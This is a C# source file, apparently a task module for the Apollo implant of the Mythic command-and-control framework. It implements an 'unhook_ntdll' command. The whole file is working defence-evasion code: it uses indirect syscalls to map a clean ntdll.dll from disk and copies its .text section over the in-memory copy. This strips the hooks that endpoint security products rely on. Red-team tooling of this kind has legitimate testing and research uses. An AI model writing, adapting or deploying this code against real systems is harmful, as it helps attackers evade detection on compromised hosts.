#define COMMAND_NAME_UPPER

#if DEBUG
#define UNHOOK_NTDLL
#endif

#if UNHOOK_NTDLL
using System;
using System.Runtime.InteropServices;
using ApolloInterop.Classes;
using ApolloInterop.Interfaces;
using ApolloInterop.Structs.MythicStructs;
using ApolloInterop.Types;
using DInvokeResolver.DInvoke.DynamicInvoke;

namespace Tasks
{
    public class unhook_ntdll : Tasking
    {
        // NtCreateFile delegate for syscall (different signature from SyscallDelegates generic one)
        private delegate uint NtCreateFileDelegate(
            out IntPtr FileHandle,
            uint DesiredAccess,
            ref OBJECT_ATTRIBUTES_INTERNAL ObjectAttributes,
            ref SyscallDelegates.IoStatusBlock IoStatusBlock,
            IntPtr AllocationSize,
            uint FileAttributes,
            uint ShareAccess,
            uint CreateDisposition,
            uint CreateOptions,
            IntPtr EaBuffer,
            uint EaLength);

        [StructLayout(LayoutKind.Sequential)]
        private struct UNICODE_STRING_INTERNAL
        {
            public ushort Length;
            public ushort MaximumLength;
            public IntPtr Buffer;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct OBJECT_ATTRIBUTES_INTERNAL
        {
            public int Length;
            public IntPtr RootDirectory;
            public IntPtr ObjectName; // -> UNICODE_STRING
            public uint Attributes;
            public IntPtr SecurityDescriptor;
            public IntPtr SecurityQualityOfService;
        }

        // Section constants
        private const uint SECTION_MAP_READ = 0x0004;
        private const uint SEC_IMAGE = 0x1000000;
        private const uint PAGE_READONLY = 0x02;
        private const uint PAGE_READWRITE = 0x04;
        private const uint PAGE_EXECUTE_READ = 0x20;
        private const uint FILE_READ_DATA = 0x0001;
        private const uint FILE_READ_ATTRIBUTES = 0x0080;
        private const uint FILE_EXECUTE = 0x0020;
        private const uint SYNCHRONIZE = 0x00100000;
        private const uint FILE_SHARE_READ = 0x00000001;
        private const uint FILE_NON_DIRECTORY_FILE = 0x00000040;
        private const uint FILE_SYNCHRONOUS_IO_NONALERT = 0x00000020;
        private const uint FILE_OPEN = 0x00000001;
        private const uint OBJ_CASE_INSENSITIVE = 0x00000040;
        private const uint SECTION_MAP_EXECUTE = 0x0008;

        public unhook_ntdll(IAgent agent, MythicTask mythicTask) : base(agent, mythicTask)
        {
        }

        private static IntPtr GetNtdllBase()
        {
            return Generic.GetLoadedModuleAddress("ntdll.dll");
        }

        /// <summary>
        /// Find .text section in a PE image.
        /// Returns (virtualAddress, virtualSize) of .text section.
        /// </summary>
        private static bool FindTextSection(IntPtr moduleBase, out uint textRva, out uint textSize)
        {
            textRva = 0;
            textSize = 0;

            int e_lfanew = Marshal.ReadInt32(moduleBase, 0x3C);
            short numberOfSections = Marshal.ReadInt16((IntPtr)(moduleBase.ToInt64() + e_lfanew + 0x6));
            short sizeOfOptionalHeader = Marshal.ReadInt16((IntPtr)(moduleBase.ToInt64() + e_lfanew + 0x14));
            long sectionStart = moduleBase.ToInt64() + e_lfanew + 0x18 + sizeOfOptionalHeader;

            for (int i = 0; i < numberOfSections; i++)
            {
                IntPtr sectionPtr = (IntPtr)(sectionStart + i * 0x28);
                byte[] nameBytes = new byte[8];
                Marshal.Copy(sectionPtr, nameBytes, 0, 8);
                string sectionName = System.Text.Encoding.ASCII.GetString(nameBytes).TrimEnd('\0');

                if (sectionName == ".text")
                {
                    textSize = (uint)Marshal.ReadInt32((IntPtr)(sectionPtr.ToInt64() + 8)); // VirtualSize
                    textRva = (uint)Marshal.ReadInt32((IntPtr)(sectionPtr.ToInt64() + 12)); // VirtualAddress
                    return true;
                }
            }
            return false;
        }

        public override void Start()
        {
            MythicTaskResponse resp;

            try
            {
                if (IntPtr.Size != 8)
                {
                    resp = CreateTaskResponse("NTDLL unhook is only supported on x64.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                ISyscallResolver syscall = _agent.GetApi().GetSyscallResolver();
                if (!syscall.IsAvailable)
                {
                    resp = CreateTaskResponse("Syscall resolver not available.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // All Nt calls go through indirect syscalls to avoid hooked ntdll functions
                var ntCreateFile = syscall.GetSyscall<NtCreateFileDelegate>("NtCreateFile");
                var ntCreateSection = syscall.GetSyscall<SyscallDelegates.NtCreateSection>("NtCreateSection");
                var ntMapViewOfSection = syscall.GetSyscall<SyscallDelegates.NtMapViewOfSection>("NtMapViewOfSection");
                var ntProtect = syscall.GetSyscall<SyscallDelegates.NtProtectVirtualMemory>("NtProtectVirtualMemory");
                var ntUnmapView = syscall.GetSyscall<SyscallDelegates.NtUnmapViewOfSection>("NtUnmapViewOfSection");
                var ntClose = syscall.GetSyscall<SyscallDelegates.NtClose>("NtClose");

                // Step 1: Get current ntdll base from PEB
                IntPtr hookedNtdllBase = GetNtdllBase();
                if (hookedNtdllBase == IntPtr.Zero)
                {
                    resp = CreateTaskResponse("Failed to locate ntdll base in PEB.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // Step 2: Open ntdll.dll from disk via NtCreateFile
                string ntdllPath = @"\??\C:\Windows\System32\ntdll.dll";
                IntPtr pNtdllPath = Marshal.StringToHGlobalUni(ntdllPath);

                UNICODE_STRING_INTERNAL uniPath = new UNICODE_STRING_INTERNAL
                {
                    Length = (ushort)(ntdllPath.Length * 2),
                    MaximumLength = (ushort)(ntdllPath.Length * 2 + 2),
                    Buffer = pNtdllPath
                };
                IntPtr pUniPath = Marshal.AllocHGlobal(Marshal.SizeOf(uniPath));
                Marshal.StructureToPtr(uniPath, pUniPath, false);

                OBJECT_ATTRIBUTES_INTERNAL oa = new OBJECT_ATTRIBUTES_INTERNAL
                {
                    Length = Marshal.SizeOf(typeof(OBJECT_ATTRIBUTES_INTERNAL)),
                    RootDirectory = IntPtr.Zero,
                    ObjectName = pUniPath,
                    Attributes = OBJ_CASE_INSENSITIVE,
                    SecurityDescriptor = IntPtr.Zero,
                    SecurityQualityOfService = IntPtr.Zero
                };

                SyscallDelegates.IoStatusBlock iosb = new SyscallDelegates.IoStatusBlock();
                IntPtr hFile;

                uint status = ntCreateFile(
                    out hFile,
                    FILE_READ_DATA | FILE_READ_ATTRIBUTES | FILE_EXECUTE | SYNCHRONIZE,
                    ref oa,
                    ref iosb,
                    IntPtr.Zero,
                    0, // FILE_ATTRIBUTE_NORMAL
                    FILE_SHARE_READ,
                    FILE_OPEN,
                    FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
                    IntPtr.Zero,
                    0);

                Marshal.FreeHGlobal(pUniPath);
                Marshal.FreeHGlobal(pNtdllPath);

                if (status != 0)
                {
                    resp = CreateTaskResponse($"NtCreateFile failed: 0x{status:X8}", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // Step 3: Create section with SEC_IMAGE
                IntPtr hSection;
                long maxSize = 0;
                status = ntCreateSection(
                    out hSection,
                    SECTION_MAP_READ | SECTION_MAP_EXECUTE,
                    IntPtr.Zero,
                    ref maxSize,
                    PAGE_READONLY,
                    SEC_IMAGE,
                    hFile);

                if (status != 0)
                {
                    ntClose(hFile);
                    resp = CreateTaskResponse($"NtCreateSection failed: 0x{status:X8}", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // Step 4: Map view of section (clean ntdll copy)
                IntPtr cleanBase = IntPtr.Zero;
                UIntPtr viewSize = UIntPtr.Zero;
                status = ntMapViewOfSection(
                    hSection,
                    (IntPtr)(-1), // current process
                    ref cleanBase,
                    IntPtr.Zero,
                    UIntPtr.Zero,
                    IntPtr.Zero,
                    ref viewSize,
                    1, // ViewUnmap
                    0,
                    PAGE_READONLY);

                if (status != 0 && status != 0x40000003) // STATUS_IMAGE_NOT_AT_BASE is OK
                {
                    ntClose(hSection);
                    ntClose(hFile);
                    resp = CreateTaskResponse($"NtMapViewOfSection failed: 0x{status:X8}", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // Step 5: Find .text sections in both copies
                uint hookedTextRva, hookedTextSize;
                uint cleanTextRva, cleanTextSize;

                if (!FindTextSection(hookedNtdllBase, out hookedTextRva, out hookedTextSize))
                {
                    ntUnmapView((IntPtr)(-1), cleanBase);
                    ntClose(hSection);
                    ntClose(hFile);
                    resp = CreateTaskResponse("Failed to find .text in hooked ntdll.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                if (!FindTextSection(cleanBase, out cleanTextRva, out cleanTextSize))
                {
                    ntUnmapView((IntPtr)(-1), cleanBase);
                    ntClose(hSection);
                    ntClose(hFile);
                    resp = CreateTaskResponse("Failed to find .text in clean ntdll.", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                IntPtr hookedTextAddr = (IntPtr)(hookedNtdllBase.ToInt64() + hookedTextRva);
                IntPtr cleanTextAddr = (IntPtr)(cleanBase.ToInt64() + cleanTextRva);
                uint textSize = Math.Min(hookedTextSize, cleanTextSize);

                // Step 6: Change hooked .text to RW
                IntPtr protAddr = hookedTextAddr;
                uint protSize = textSize;
                status = ntProtect(
                    (IntPtr)(-1),
                    ref protAddr,
                    ref protSize,
                    PAGE_READWRITE,
                    out uint oldProtect);

                if (status != 0)
                {
                    ntUnmapView((IntPtr)(-1), cleanBase);
                    ntClose(hSection);
                    ntClose(hFile);
                    resp = CreateTaskResponse($"NtProtectVirtualMemory (RW) failed: 0x{status:X8}", true, "error");
                    _agent.GetTaskManager().AddTaskResponseToQueue(resp);
                    return;
                }

                // Step 7: Copy clean .text over hooked .text
                // Use byte-by-byte copy via unsafe or Marshal
                byte[] cleanTextBytes = new byte[textSize];
                Marshal.Copy(cleanTextAddr, cleanTextBytes, 0, (int)textSize);
                Marshal.Copy(cleanTextBytes, 0, hookedTextAddr, (int)textSize);

                // Step 8: Restore protection to RX
                protAddr = hookedTextAddr;
                protSize = textSize;
                ntProtect(
                    (IntPtr)(-1),
                    ref protAddr,
                    ref protSize,
                    PAGE_EXECUTE_READ,
                    out _);

                // Step 9: Cleanup
                ntUnmapView((IntPtr)(-1), cleanBase);
                ntClose(hSection);
                ntClose(hFile);

                resp = CreateTaskResponse(
                    $"NTDLL unhook complete. Restored {textSize} bytes in .text section at 0x{hookedTextAddr.ToInt64():X16}.",
                    true, "completed");
            }
            catch (Exception ex)
            {
                resp = CreateTaskResponse($"NTDLL unhook failed: {ex.Message}", true, "error");
            }

            _agent.GetTaskManager().AddTaskResponseToQueue(resp);
        }
    }
}
#endif
